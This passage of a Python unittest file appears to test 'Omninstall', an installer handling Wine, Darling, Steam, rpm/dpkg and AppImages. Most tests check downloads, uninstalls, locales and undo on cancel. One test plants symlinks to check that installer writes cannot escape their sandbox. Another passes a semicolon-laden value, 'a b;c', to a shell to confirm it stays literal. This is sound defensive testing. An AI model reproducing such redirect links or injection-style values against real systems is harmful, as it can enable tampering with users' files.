        self.fails(core.fetch_json, url, max_age=3600)
        core.urllib.request.urlopen = lambda *a, **k: Web(b'{"a": 1}')
        self.assertEqual(core.fetch_json(url, max_age=3600), {"a": 1})
        for odd in ([], {"tag_name": "v1", "assets": [{"name": None}]}, {"tag_name": "v1", "assets": ["x"]}, None):
            self.swap(links.windows, fetch_json=lambda *a, **k: odd, fetch=lambda *a, **k: b"", assets_html=lambda *a: [])
            self.assertEqual(links.release("a/b")[1], [], odd)
            self.assertEqual([f() for _tag, f in links.windows.releases("a/b")], [], odd)

    def test_motor_sin_el_cupo_de_github(self):
        """P47: GitHub answers 60 queries an hour per connection. Without them, no engine (Lunaria, Darling, bundletool) could be downloaded."""
        import apple
        import windows
        base, sha = "https://github.com/a/b/releases", "a" * 64
        pages = {base + ".atom": "".join(f'<link rel="alternate" href="{base}/tag/{t}"/>' for t in ("2.0-rc2", "1.23", "1.22")),
                 base + "/expanded_assets/1.23": f'<a href="/a/b/releases/download/1.23/x.tar.xz">x</a> sha256:{sha}'}
        asked = []

        def fetch(url, *a, **k):
            asked.append(url)
            if url not in pages:
                raise core.OmninstallError("Cupo agotado", "rate limit exceeded")
            return pages[url].encode()
        self.swap(core, fetch=fetch)
        self.swap(windows, fetch=fetch)
        files = next(files for tag, files in windows.releases("a/b") if tag == "1.23")
        self.assertEqual([(f["browser_download_url"], f["digest"]) for f in files()], [(base + "/download/1.23/x.tar.xz", "sha256:" + sha)])
        self.assertEqual([u for u in asked if "expanded" in u], [base + "/expanded_assets/1.23"])   # only the page that is needed
        self.swap(apple, which=lambda n: None)
        self.fails(apple.get_darling, None)   # no answer at all: it says so

    def test_motor_probado_y_no_el_ultimo(self):
        """P51: Wine 11.22 and later crash with some installers. The engine is the one tried, with its SHA-256, and what was installed with another keeps it."""
        import windows
        ver, sha = windows.WINE
        self.assertRegex(sha, r"^[0-9a-f]{64}$")
        self.assertTrue((11, 0) <= tuple(map(int, ver.split("."))) < (11, 22) and ver != "11.20", ver)
        self.swap(windows, ENGINES=self.d, box_on=lambda ctx: None, system_wine=lambda: (None, 0))
        got = []

        def unpack(ctx, *a):
            got.append(a)
            (self.d / a[2] / "bin").mkdir(parents=True)
            (self.d / a[2] / "bin/wine").touch()
        for n in ("wine-11.23", "wine-99.0"):   # downloaded by an Omninstall of before
            (self.d / n / "bin").mkdir(parents=True)
            (self.d / n / "bin/wine").touch()
        self.assertIsNone(windows.wine_bin())
        self.swap(windows, unpack_engine=unpack)
        windows.get_engine(Ctx())
        windows.get_engine(Ctx())   # already there: once is enough
        self.assertEqual(got, [(f"https://github.com/Kron4ek/Wine-Builds/releases/download/{ver}/wine-{ver}-amd64-wow64.tar.xz", sha, f"wine-{ver}")])
        self.assertEqual(windows.wine_bin(), str(self.d / f"wine-{ver}/bin/wine"))
        self.assertEqual(windows.wine_bin({"wine": str(self.d / "wine-11.23/bin/wine")}), str(self.d / "wine-11.23/bin/wine"))

    def test_motor_que_no_se_descarga(self):
        """Without a connection the Wine of the distro serves, if it is good enough; if not, it says why."""
        import windows

        def cut(ctx, *a):
            raise core.OmninstallError("Falló la descarga: x", "Download failed: x")
        self.swap(windows, ENGINES=self.d, box_on=lambda ctx: None, unpack_engine=cut)
        for major, good in ((9, True), (7, False), (0, False)):
            self.swap(windows, system_wine=lambda: ("/usr/bin/wine", major))
            windows.get_engine(Ctx()) if good else self.fails(windows.get_engine, Ctx())

    @needs_box
    def test_instalador_que_se_cae_no_espera_un_clic(self):
        """P51: an installer that crashed stayed 15 minutes behind the window of Wine's debugger, which nobody sees in a silent installation."""
        import windows
        pfx, seen = self.d / "pfx", self.d / "pfx/seen"
        pfx.mkdir()
        env = {"WINE": "/bin/sh", "WINESERVER": "/bin/true", "WINEDLLOVERRIDES": "winemenubuilder.exe=d"}
        order = ["/bin/sh", "-c", f'printf %s "$WINEDLLOVERRIDES" > {shlex.quote(str(seen))}; exit 5']
        self.assertEqual(windows.run_setup(Ctx(), order, env, pfx, True), 5)
        self.assertEqual(seen.read_text(), "winemenubuilder.exe=d;winedbg.exe=d")
        got = []
        windows.wine_run(unittest.mock.Mock(run=lambda argv, env, **k: got.append(env)), pfx, ["/bin/true"], {})
        self.assertEqual(got, [{"WINEDLLOVERRIDES": "winedbg.exe=d"}])
        self.assertNotIn("winedbg", windows.env_for(pfx, "/bin/sh")["WINEDLLOVERRIDES"])   # an app opened from the menu does say that it crashed

    def test_wine_del_sistema_a_medias(self):
        """P51: with only the 32-bit half of the distro's Wine, no 64-bit program opened («bad EXE format»): it does not count as an engine."""
        import directx
        import windows
        wine = self.d / "bin/wine"
        wine.parent.mkdir()
        wine.touch()
        self.swap(windows, which=lambda n: str(wine))
        self.swap(directx, wine_version=lambda w: (9, 0))
        for lib, good in (("lib/i386-linux-gnu/wine/i386-unix", False), ("lib/x86_64-linux-gnu/wine/x86_64-unix", True)):
            (self.d / lib).mkdir(parents=True)
            (self.d / lib / "ntdll.so").touch()
            self.assertEqual(windows.system_wine(), (str(wine), 9) if good else (None, 0))
    def test_indice_de_winget_sin_conexion(self):
        import catalog
        db = self.d / "winget.db"
        with contextlib.closing(sqlite3.connect(db)) as c:
            c.execute("CREATE TABLE packages (id)")
        os.utime(db, (1, 1))
        calls = []
        def no(*a, **k):
            calls.append(1)
            raise core.OmninstallError("sin red", "no network")
        self.swap(catalog, WINGET_DB=db, fetch=no)
        for _ in range(2):   # the old one serves, and it does not wait for the network in every search
            with contextlib.closing(catalog.winget_db()) as c:
                self.assertEqual(c.execute("SELECT count(*) FROM packages").fetchone(), (0,))
        self.assertEqual(len(calls), 1)
        db.unlink()
        self.fails(catalog.winget_db)

    def test_un_repositorio_roto_no_para_lo_demas(self):
        r = subprocess.run(core.lenient(["sh", "-c", "echo \"$1\"; exit 100", "x", "a b;c"]), stdout=subprocess.PIPE, text=True)
        self.assertEqual((r.returncode, r.stdout.splitlines()[0]), (0, "a b;c"))
        step = system.PM("apk").install(["hola"])
        self.assertEqual(step.root[0][:2], ["/bin/sh", "-c"])
        self.assertEqual(step.shown, [system.PM("apk").t["refresh"], step.root[1]])   # the window shows the simple order
        ok = system.PM("zypper").install(["hola"]).ok
        self.assertTrue(102 in ok and 1 not in ok)                                    # done, restart the PC

    # --- names
    def test_nombres_de_otros_alfabetos(self):
        names = [core.slug(x) for x in ("微信", "微博", "Яндекс Браузер", "Яндекс Музыка")]
        self.assertEqual(len(set(names)), 4)
        self.assertTrue(all(re.fullmatch(r"[A-Za-z0-9._+-]+", n) for n in names), names)
        self.assertEqual((core.slug("Peña"), core.slug("GIMP")), ("Pe-a", "GIMP"))   # the ones already installed keep theirs
        self.assertEqual((core.norm("Café-Ñandú"), core.norm("微信"), core.norm("++")), ("cafenandu", "微信", ""))

    def test_buscar_en_otros_alfabetos(self):
        fake = [("微信", "flatpak:com.tencent.WeChat"), ("微博", "flatpak:com.sina.Weibo")]
        self.swap(store, SOURCES={"flathub": lambda q: [{"name": n, "summary": core.T("x", "x"), "refs": [r], "source": "flathub"} for n, r in fake]})
        self.assertEqual([r["name"] for r in store.search("微博")["results"]], ["微博", "微信"])    # two apps, and none of Omninstall's
        self.assertEqual(len(store.search("++")["results"]), 2)
        self.swap(uninstaller, installed_packages=lambda: set())
        self.swap(uninstaller, _cache={"at": 0, "data": {"omninstall": [], "pc": [{"id": "menu:a", "name": "搜狗", "kind": "menu", "ref": "a"}]}}, _have={})
        self.assertIsNone(uninstaller.mark([{"name": "微信", "refs": []}], wait=False)[0]["have"])           # another app, not «installed»

    def test_nombre_del_enlace_directo(self):
        """https://…/Nota-1.2.AppImage installs «Nota», so that 1.3 replaces it; a GitHub project gives its name."""
        got, card = [], {"family": "linux", "kind": "appimage", "name": "Nota", "version": "1.2"}
        self.swap(links, download=lambda ctx, url, dest, digest=None: dest, inspect_steps=lambda ctx, f, make, t: make(card), best_route_steps=lambda c: got.append(c["name"]))
        url = "https://bueno.example/Nota-1.2.AppImage"
        links.resolve(url)[1][0].build({})[0].fn(Ctx())
        links.download_route("x", core.T("x", "x"), None, "best", url, "nota-app").build({})[0].fn(Ctx())
        self.assertEqual(got, ["Nota", "nota-app"])

    def test_carpeta_con_el_mismo_nombre(self):
        cli = load_cli()
        (self.d / "firefox").mkdir()
        self.addCleanup(os.chdir, os.getcwd())
        os.chdir(self.d)
        self.swap(store, search=lambda q: {"results": [{"name": "Firefox", "sources": ["apt"], "summary": core.T("x", "x"), "refs": []}]}, routes_for=lambda refs, name: ["de la tienda"])
        with contextlib.redirect_stdout(io.StringIO()) as said:
            self.assertEqual(cli.routes_for("firefox"), ("Firefox", ["de la tienda"]))
        self.assertIn("./firefox", said.getvalue())
        self.swap(links, file_routes=lambda card: ["de la carpeta"])
        with contextlib.redirect_stdout(io.StringIO()):
            self.assertEqual(cli.routes_for("./firefox")[1], ["de la carpeta"])

    def test_ruta_parecida_no_es_la_misma(self):
        keep = json.dumps({"a": {"paths": ["/x/apps/foobar"], "wine": "/x/engines/wine-11.2/bin/wine"}})
        self.assertEqual([core.mentioned(p, keep) for p in ("/x/apps/foo", "/x/apps/foobar", "/x/engines/wine-11.2", "/x/engines/wine-11")], [False, True, True, False])

    def test_ajustes_del_nombre_viejo(self):
        self.swap(core, SHARE=self.d, DATA=self.d / "omninstall")
        (self.d / core.OLD).mkdir()
        (self.d / core.OLD / "settings.json").write_text('{"donate_hidden": 5}')
        with unittest.mock.patch.dict(os.environ):
            del os.environ["OMNINSTALL_HOME"]
            self.assertEqual(core.settings(), {"donate_hidden": 5})
            core.settings(donate_hidden=7)
            self.assertEqual(core.settings(), {"donate_hidden": 7})
        self.assertIn("5", (self.d / core.OLD / "settings.json").read_text())   # the old one is only read

    def test_papelera_con_nombres_larguisimos(self):
        self.swap(uninstaller, HOME=self.d)
        for _ in range(2):
            f = self.d / ("ñ" * 126 + "x")   # 253 bytes: it fits, but not with «.trashinfo»
            f.write_text("x")
            uninstaller.trash(f)
            self.assertFalse(f.exists())
        files, info = (sorted(p.name for p in (self.d / ".local/share/Trash" / x).iterdir()) for x in ("files", "info"))
        self.assertEqual((sorted(n + ".trashinfo" for n in files), len(files)), (info, 2))
        self.assertIn("%C3%B1" * 126 + "x", (self.d / ".local/share/Trash/info" / info[0]).read_text())   # where it goes back to, whole

    # --- unpacking and what each app leaves
    def test_zip_hecho_en_windows(self):
        with zipfile.ZipFile(self.d / "a.zip", "w") as z:
            z.writestr("App\\", b"")
            z.writestr("App\\datos\\x.txt", b"x")
        formats.extract_zip(self.d / "a.zip", self.d / "fuera")
        self.assertEqual((self.d / "fuera/App/datos/x.txt").read_bytes(), b"x")

    def test_pkg_de_mac_reinstalado(self):
        """What the first time added is still known after installing again: it leaves whole."""
        import apple
        (self.d / "h.pkg").write_bytes(b"x")
        card = {"name": "Hola", "kind": "macpkg", "path": str(self.d / "h.pkg"), "version": "1"}
        self.swap(apple, LOWER=self.d / "base", PREFIX=self.d / "prefijo")
        go = apple.darling_steps(card)[-1].fn
        for before, after in (({"usr"}, {"usr", "usr/hola"}), ({"usr", "usr/hola"}, {"usr", "usr/hola", "usr/nuevo"})):
            (self.d / "base/usr").mkdir(parents=True, exist_ok=True)
            seen = iter((before, after))
            self.swap(apple, prefix_files=lambda: next(seen))
            go(Runs())
        self.assertEqual(core.Registry.all()["mac.hola"]["darling"], ["usr/hola", "usr/nuevo"])

    # --- Windows
    def test_office_otra_vez_sin_salir_de_su_windows(self):
        """Installed again, over a Windows where a macro could have left links: Microsoft's installer and its settings were written through them."""
        import windows
        box, mine, away = core.WINDOWS / "microsoft-365/drive_c/omninstall", self.d / "mine.txt", self.d / "away"
        self.addCleanup(shutil.rmtree, core.WINDOWS / "microsoft-365", True)
        box.mkdir(parents=True)
        away.mkdir()
        mine.write_text("mine")
        for n in ("setup.exe", "setup.exe.part", "omninstall.xml"):
            (box / n).symlink_to(mine)

        def fetched(ctx, url, dest):
            dest.parent.mkdir(parents=True, exist_ok=True)
            for f in (dest.with_name(dest.name + ".part"), dest):
                f.write_text("theirs")
            return dest
        self.swap(windows, office_engine=lambda: "/usr/bin/wine", download=fetched, run_setup=lambda *a: 5)
        install = windows.office_steps()[-1].fn
        with self.assertRaises(core.OmninstallError) as e:   # code 5: it left no Office
            install(Ctx())
        self.assertIn("5", e.exception.text["en"])
        self.assertIn("<Configuration>", (box / "omninstall.xml").read_text())
        shutil.rmtree(box)
        box.symlink_to(away)
        self.assertRaises(core.OmninstallError, install, Ctx())
        self.assertEqual((mine.read_text(), [*away.iterdir()]), ("mine", []))

    def test_idioma_de_office(self):
        import windows
        for given, lang in (("es_ES.UTF-8", "es-es"), ("es_MX.UTF-8", "es-es"), ("es_CO", "es-es"), ("en_GB.UTF-8", "en-us"), ("C.UTF-8", "en-us"), ("", "en-us"), ("pt_BR", "pt-br"), ("pt_AO", "pt-pt"),
                            ("de_AT@euro", "de-de"), ("fr_CA", "fr-fr"), ("nn_NO", "nb-no"), ("sr_RS@latin", "sr-latn-rs"), ("zh_HK", "zh-tw"), ("zh_SG", "zh-cn"), ("eu_ES", "en-us")):
            self.assertEqual(windows.office_lang(given), lang, given)

    def test_dos_iso_no_chocan(self):
        """Each Windows of its own has its port, also when another one is off; one that exists keeps the one it has."""
        import windows
        ports = {"vieja": 8123}
        self.swap(windows, vm_state=lambda name="": "exited" if name in ports else "", oci=lambda: "podman",
                  out=lambda argv, *a, **k: '{"8006/tcp":[{"HostIp":"127.0.0.1","HostPort":"%d"}]}' % ports[argv[-1]])
        with socket.socket() as busy:
            busy.bind(("127.0.0.1", 0))
            busy.listen()
            first = busy.getsockname()[1]
            a = windows.vm_port("a", first)
            self.assertGreater(a, first)
            set_registry({"vm.a": {"id": "vm.a", "name": "a", "kind": "vm", "launch": ["xdg-open", f"http://127.0.0.1:{a}/"]}})
            self.assertGreater(windows.vm_port("b", first), a)
        self.assertEqual(windows.vm_port("vieja", first), 8123)

    @needs_box
    def test_instalador_lento_no_es_colgado(self):
        """A big one on an old disk takes long, but it writes; one that writes nothing and leaves no program is stuck."""
        import windows
        pfx = self.d / "pfx"
        pfx.mkdir()
        env, free, wrote = {"WINE": "/bin/sh", "WINESERVER": "/bin/true"}, iter(range(10 ** 12, 0, -(8 << 20))), iter(range(0, 10 ** 12, 8 << 20))
        self.swap(windows, STUCK=(0.5, 0.4))
        full = unittest.mock.patch.object(windows.shutil, "disk_usage", lambda p: unittest.mock.Mock(free=10 ** 12))
        with full, unittest.mock.patch.object(windows.jail, "written", lambda p: {"7": next(wrote)}):
            self.assertEqual(windows.run_setup(Ctx(), ["/bin/sh", "-c", "sleep 4"], env, pfx, True), 0)
        with unittest.mock.patch.object(windows.jail, "written", lambda p: {}), \
                unittest.mock.patch.object(windows.shutil, "disk_usage", lambda p: unittest.mock.Mock(free=next(free))):   # where the system does not say who writes
            self.assertEqual(windows.run_setup(Ctx(), ["/bin/sh", "-c", "sleep 4"], env, pfx, True), 0)
        t0 = time.time()
        with full:
            self.fails(windows.run_setup, Ctx(), ["/bin/sh", "-c", "sleep 60"], env, pfx, True)
        self.assertLess(time.time() - t0, 30)

    @needs_box
    def test_instalador_que_espera_una_respuesta(self):
        """P53: it was closed after 5 minutes waiting for an answer, because its own .exe unpacked in Temp counted as the installed program."""
        import windows
        for old in (False, True):   # also when it is installed again over the one there was
            with self.subTest(old=old):
                pfx = self.d / f"espera-{old}"
                app, tmp = pfx / "drive_c/Program Files/App/app.exe", pfx / "drive_c/users/yo/AppData/Local/Temp/is-1/setup.exe"
                pfx.mkdir()
                if old:
                    app.parent.mkdir(parents=True)
                    app.write_text("MZ")
                script = f"mkdir -p '{tmp.parent}' '{app.parent}'; printf MZ > '{tmp}'; sleep 5; printf MZ > '{app}'; exit 0"
                self.swap(windows, STUCK=(0.5, 0.4), CALM=1)
                with unittest.mock.patch.object(windows.jail, "written", lambda p: {"1": 0}):
                    self.assertEqual(windows.run_setup(Ctx(), ["/bin/sh", "-c", script], {"WINE": "/bin/sh", "WINESERVER": "/bin/true"}, pfx, False), 0)
                self.assertGreater(app.stat().st_mtime, tmp.stat().st_mtime + 4)
                self.assertEqual(windows.exes(pfx), {str(app)})

    # --- the engine: what is cancelled, cut off or answered «no» leaves everything as it was
    def programs(self, **scripts):
        """Fake programs, the first ones in the PATH."""
        folder = self.d / "bin"
        folder.mkdir(exist_ok=True)
        for name, body in scripts.items():
            f = folder / name.replace("_", "-")
            f.write_text("#!/bin/sh\n" + body)
            f.chmod(0o755)
        p = unittest.mock.patch.dict(os.environ, PATH=f"{folder}:{os.environ['PATH']}")
        p.start()
        self.addCleanup(p.stop)

    def does(self, steps):
        job = core.Job(core.T("x", "x"), steps)
        core.work(job)
        return job

    def test_desinstalador_de_windows_cancelado(self):
        """Closing its uninstaller half way swept the data of a program that was still installed."""
        import windows
        prefix = self.d / "win"
        prefix.mkdir()
        reg, clock = prefix / "system.reg", iter(range(10 ** 9, 2 * 10 ** 9, 100))

        def write(there):
            key = '[Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Uninstall\\\\Cosa] 1\n"DisplayName"="Cosa"\n'
            reg.write_text("WINE REGISTRY Version 2\n" + key * there)
            os.utime(reg, (next(clock),) * 2)
        it = {"name": "Cosa", "key": "Cosa", "prefix": str(prefix)}
        write(True)
        self.swap(jail, alive=lambda p: 0)
        self.swap(windows, wine_run=lambda *a, **k: 0)
        self.assertIn("sigue instalado", self.fails(uninstaller.wine_uninstall, Ctx(), it, ["wine"], {}).text["es"])
        self.swap(windows, wine_run=lambda *a, **k: write(False))                     # it did remove it
        uninstaller.wine_uninstall(Ctx(), it, ["wine"], {})
        write(True)
        left = iter((1, 1))
        self.swap(windows, wine_run=lambda *a, **k: 0)
        self.swap(jail, alive=lambda p: next(left, None) or write(False) or 1)        # the first process ends and a second one goes on
        uninstaller.wine_uninstall(Ctx(), it, ["wine"], {})
        write(True)
        self.swap(uninstaller, ASK_WAIT=-1)                                           # nobody ever answers
        self.swap(jail, alive=lambda p: 1)
        self.fails(uninstaller.wine_uninstall, Ctx(), it, ["wine"], {})

    def test_juego_de_steam_que_no_se_quita(self):
        """Saying «no» in Steam's window swept the saved games of a game that was still installed."""
        home, disk, opened = self.d / "casa", self.d / "otro disco", []
        self.programs(steam="", flatpak="")
        self.swap(uninstaller, HOME=home, ASK_WAIT=-1)
        self.swap(core, launch=lambda argv, *a, **k: opened.append([os.path.basename(argv[0]), *argv[1:]]))
        lib = home / ".local/share/Steam/steamapps"
        (disk / "steamapps").mkdir(parents=True)
        lib.mkdir(parents=True)
        (home / ".steam").mkdir()
        (home / ".steam/steam").symlink_to(lib.parent)
        (lib / "libraryfolders.vdf").write_text('"libraryfolders"\n{\n "0"\n {\n  "path"\t\t"%s"\n }\n "1"\n {\n  "path"\t\t"%s"\n }\n}\n' % (lib.parent, disk))
        note = disk / "steamapps/appmanifest_440.acf"                                 # on another disk, as many people have them
        note.write_text("x")
        self.assertEqual(uninstaller.steam_notes("440"), [str(note)])
        self.fails(uninstaller.steam_uninstall, Ctx(), "440")
        self.assertEqual(opened, [["steam", "steam://uninstall/440"]])
        self.swap(uninstaller, ASK_WAIT=60)
        self.swap(core, launch=lambda argv, *a, **k: note.unlink())
        uninstaller.steam_uninstall(Ctx(), "440")
        self.swap(core, launch=lambda *a, **k: self.fail("it is no longer installed"))
        uninstaller.steam_uninstall(Ctx(), "440")
        disk.rename(self.d / "desenchufado")                                          # that disk is not plugged in: it cannot be known
        self.assertIn(str(disk), self.fails(uninstaller.steam_uninstall, Ctx(), "440").text["es"])
        (self.d / "desenchufado").rename(disk)
        flat = home / ".var/app/com.valvesoftware.Steam/.local/share/Steam/steamapps/appmanifest_440.acf"
        flat.parent.mkdir(parents=True)
        flat.write_text("x")
        opened.clear()
        self.swap(core, launch=lambda argv, *a, **k: (opened.append([os.path.basename(argv[0]), *argv[1:]]), flat.unlink()))
        uninstaller.steam_uninstall(Ctx(), "440")
        self.assertEqual(opened, [["flatpak", "run", "com.valvesoftware.Steam", "steam://uninstall/440"]])

    def test_que_mas_se_va_en_fedora_y_opensuse(self):
        """dnf and zypper only simulate as root, so the window promised that nothing else would go."""
        db = {"lib": (["lib", "libx.so.1", "smtp"], ["/usr/bin/x-tool", "/usr/share/doc/x"], []), "app": (["app"], [], ["libx.so.1", "libc.so.6"]),
              "gui": (["gui"], [], ["app"]), "correo": (["correo"], [], ["smtp"]), "postfix": (["postfix", "smtp"], [], []),
              "guion": (["guion"], [], ["/usr/bin/x-tool"]), "suelto": (["suelto"], [], ["libc.so.6"])}

        def rpm(argv, *a, **k):
            a = [x for x in argv[2:] if x not in ("--qf", "N:%{NAME}\\n")]
            what, rest = a[0], a[1:]
            if what == "--whatrequires":
                return "".join(f"N:{n}\n" for n, (_, _, need) in db.items() if set(need) & set(rest)) or "no package requires it\n"
            if what == "--whatprovides":
                return "".join(f"N:{n}\n" for n, (gives, files, _) in db.items() if set(gives + files) & set(rest)) or "no package provides it\n"
            return "\n".join(x for n in rest for x in db[n][{"--provides": 0, "-l": 1, "--requires": 2}[what]]) or ("(contains no files)\n" if what == "-l" else "")
        self.swap(uninstaller, out=rpm)
        self.assertEqual(uninstaller.rpm_dependents(["lib"]), ["lib", "app", "gui", "guion"])   # «correo» stays: postfix gives smtp too
        self.assertEqual(uninstaller.rpm_dependents(["suelto"]), ["suelto"])
        self.swap(uninstaller, which=lambda *a: "/usr/bin/rpm")
        for n in uninstaller.RPM:
            self.swap(uninstaller, pm=lambda n=n: type("P", (), {"name": n, "t": {}})())
            self.assertEqual(uninstaller.simulate(["app"]), (["app", "gui"], True), n)
        for mute in ("--provides", "--whatrequires"):                                  # it does not answer: that is not «nothing else goes»
            self.swap(uninstaller, out=lambda argv, *a, mute=mute, **k: "" if mute in argv else rpm(argv))
            self.assertEqual(uninstaller.simulate(["app"]), (["app"], False), mute)

    def test_actualizaciones_de_snap(self):
        import upkeep
        self.programs(snap='[ "$1 $2" = "refresh --list" ] && printf "Name Version Rev Size Publisher Notes\\nfirefox 130 1 9MB mozilla -\\nspotify 1.2 2 9MB spotify -\\n"')
        self.swap(upkeep, pm=lambda: type("P", (), {"name": "apt", "updates": lambda s: ["vlc"]})(), flatpak_updates=lambda: [])
        got = upkeep.updates()
        self.assertEqual((got["snap"], got["total"]), (["firefox", "spotify"], 3))
        self.programs(snap='echo "All snaps up to date." >&2')
        self.assertEqual(upkeep.updates()["total"], 1)

    @unittest.skipUnless(shutil.which("dpkg-deb") and shutil.which("dpkg"), "needs dpkg")
    def test_archivo_de_configuracion_editado(self):
        """dpkg asks whether to keep the /etc file you edited; with nobody to answer, updating failed and left the package half done."""
        root = self.d / "raiz"
        for d in ("var/lib/dpkg/updates", "var/lib/dpkg/info", "var/lib/dpkg/triggers"):
            (root / d).mkdir(parents=True)
        (root / "var/lib/dpkg/status").write_text("")

        def deb(version):
            p = self.d / f"v{version}"
            (p / "DEBIAN").mkdir(parents=True)
            (p / "etc").mkdir()
            (p / "etc/cosa.conf").write_text(f"de fábrica {version}\n")
            (p / "DEBIAN/conffiles").write_text("/etc/cosa.conf\n")
            (p / "DEBIAN/control").write_text(f"Package: cosa\nVersion: {version}\nArchitecture: all\nMaintainer: x <x@x.example>\nDescription: x\n")
            subprocess.run(["dpkg-deb", "-Znone", "--root-owner-group", "--build", str(p), str(self.d / f"{version}.deb")], check=True, stdout=subprocess.DEVNULL)
            return ["dpkg", f"--root={root}", "--log=/dev/null", "--force-not-root", "--force-bad-path", "--force-script-chrootless", "-i", str(self.d / f"{version}.deb")]

        def go(argv):
            return subprocess.run(argv, stdin=subprocess.DEVNULL, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, env=dict(os.environ, LC_ALL="C"))
        with unittest.mock.patch.object(core, "which", lambda *a: "/usr/bin/pkexec"), unittest.mock.patch.dict(os.environ, DISPLAY=":0"):
            as_user = lambda cmd: core.as_root([cmd])[-3:]   # noqa: E731 the same shell line, without the password
            r = go(as_user(deb("1")))
            self.assertEqual(r.returncode, 0, r.stdout)
            (root / "etc/cosa.conf").write_text("lo mío\n")
            two = deb("2")
            self.assertNotEqual(go(two).returncode, 0)       # what happened before
            r = go(as_user(two))
        self.assertEqual(r.returncode, 0, r.stdout)
        self.assertEqual((root / "etc/cosa.conf").read_text(), "lo mío\n")
        self.assertIn("ok installed", (root / "var/lib/dpkg/status").read_text())

    def test_apt_espera_su_turno(self):
        """With the update manager at work, everything failed at once: «could not get lock»."""
        t = system.PM("apt").t
        for k in ("refresh", "install", "file", "remove", "upgrade", "orphans"):
            self.assertIn("DPkg::Lock::Timeout=300", t[k], k)

    def test_cancelar_dos_veces(self):
        """A second «Cancel» cut what was being taken back, and Omninstall thought it had finished."""
        q, going, back = core.Queue(), threading.Event(), self.d / "devuelto"

        def step(ctx):
            ctx.undo.append(lambda: ctx.run(["sh", "-c", f"sleep 0.6; echo x > {shlex.quote(str(back))}"]))
            going.set()
            ctx.run(["sleep", "30"])
        job = q.add(core.Job(core.T("x", "x"), [core.Step(core.T("x", "x"), fn=step)]))
        self.assertTrue(going.wait(10))
        time.sleep(0.2)
        job.cancel()
        end = time.time() + 10
        while not job._undoing and time.time() < end:
            time.sleep(0.01)
        self.assertTrue(q.busy())
        job.cancel()
        while q.busy() and time.time() < end:
            time.sleep(0.02)
        self.assertEqual((job.state, back.exists()), ("cancelled", True))

    def test_appimage_mal_hecho_o_sin_fuse(self):
        """A badly written menu entry stopped the installation; and new systems no longer bring the old libfuse most of them need."""
        import linux
        f = self.d / "Nota.AppImage"
        f.write_bytes(b"\x7fELF" + b"\0" * 60 + b"dlopen libfuse.so.2\0")
        self.swap(linux.F, elf_info=lambda p: {"end": 90})
        self.swap(linux, which=lambda *a: "/usr/bin/" + a[0])
        self.swap(linux.os.path, exists=lambda p, real=os.path.exists: p == "/dev/fuse" or real(p))
        lib = [None]
        self.swap(linux.ctypes.util, find_library=lambda n: lib[0])

        class Unpacks(Runs):
            def run(self, argv, **k):
                if "unsquashfs" in str(argv[0]):
                    meta = Path(str(argv[argv.index("-d") + 1]))
                    meta.mkdir()
                    (meta / "nota.desktop").write_text("Name=sin sección\n[Desktop Entry\nName=Nota\nName=Nota\n")
                return super().run(argv, **k)
        card = {"name": "Nota", "path": str(f), "version": "1", "kind": "appimage"}
        linux.appimage_steps(card)[0].fn(Unpacks())
        self.assertEqual(core.Registry.all()["nota"]["env"], {"APPIMAGE_EXTRACT_AND_RUN": "1"})
        lib[0] = "libfuse.so.2"
        self.assertTrue(linux.has_fuse(f, 90))
        lib[0] = None
        f.write_bytes(b"\x7fELF" + b"\0" * 90)                # the new ones carry their own
        self.assertTrue(linux.has_fuse(f, 90))
        self.swap(linux, which=lambda *a: None)
        self.assertFalse(linux.has_fuse(f, 90))

    def test_pkg_de_mac_cancelado(self):
        """Half an installation stayed inside Darling with nothing noted."""
        import apple
        prefix = self.d / "prefijo"
        for p in ("usr/base", "usr/a-medias", "private/tmp"):
            (prefix / p).mkdir(parents=True)
        (prefix / "private/tmp/omninstall-install.pkg").write_text("x")
        (self.d / "h.pkg").write_bytes(b"x")
        seen = iter(({"usr", "usr/base"}, {"usr", "usr/base", "usr/a-medias"}))
        self.swap(apple, LOWER=self.d / "base", PREFIX=prefix, prefix_files=lambda: next(seen))
        (self.d / "base/usr").mkdir(parents=True)
        ctx = Runs()
        run = ctx.run
        ctx.run = lambda argv, **k: (_ for _ in ()).throw(core.OmninstallError("no", "no")) if "installer" in argv else run(argv, **k)
        self.fails(apple.darling_steps({"name": "Hola", "kind": "macpkg", "path": str(self.d / "h.pkg"), "version": "1"})[-1].fn, ctx)
        self.assertEqual(len(ctx.undo), 1)
        ctx.undo[0]()
        self.assertEqual(sorted(str(p.relative_to(prefix)) for p in prefix.rglob("*")), ["private", "private/tmp", "usr", "usr/base"])
        self.assertIn(["darling", "shutdown"], ctx.ran)

    def test_comprimido_danado(self):
        """A broken .tar.xz ended in «internal error». Each compressor complains in its own way: none may reach the window."""
        for kind in ("xz", "gz", "bz2"):
            b = io.BytesIO()
            with tarfile.open(fileobj=b, mode="w:" + kind) as t:
                for i in range(20):
                    i, data = tarfile.TarInfo(f"app/{i}"), os.urandom(5000)
                    i.size = len(data)
                    t.addfile(i, io.BytesIO(data))
            whole = b.getvalue()
            for at in (12, 40, len(whole) // 2, len(whole) - 30):
                self.assertIn("trust", self.look(f"roto-{at}.tar.{kind}", whole[:at] + b"\xff" * 9 + whole[at + 9:]), (kind, at))

    def test_primer_pkg_de_mac(self):
        """The first start of Darling creates the whole of macOS: it was noted as part of the first app, and removing that app broke Darling."""
        import apple
        files, ctx = {"usr"}, Runs()
        run = ctx.run

        def go(argv, **k):
            files.add("usr/macos")
            if "installer" in argv:
                files.add("usr/app")
            return run(argv, **k)
        ctx.run = go
        self.swap(apple, prefix_files=lambda: set(files), PREFIX=self.d / "p", LOWER=self.d / "b")
        (self.d / "h.pkg").write_bytes(b"x")
        apple.darling_steps({"name": "Hola", "kind": "macpkg", "path": str(self.d / "h.pkg"), "version": "1"})[-1].fn(ctx)
        self.assertEqual(core.Registry.all()["mac.hola"]["darling"], ["usr/app"])

    def test_reinstalar_con_pipx(self):
        """pipx deletes the environment of an installation that fails, also the one that was working. And a broken one is still there."""
        import linux
        venvs, venv = self.d / "venvs", self.d / "venvs/mi-cosa"
        self.programs(pipx=f"""v={shlex.quote(str(venv))}
case "$1" in
environment) echo {shlex.quote(str(venvs))};;
list) [ -d "$v" ] && echo '{{"venvs": {{"mi-cosa": {{"metadata": {{"main_package": {{"apps": ["cosa"], "package_version": "1.2"}}}}}}}}}}' || echo '{{"venvs": {{}}}}'; exit 1;;
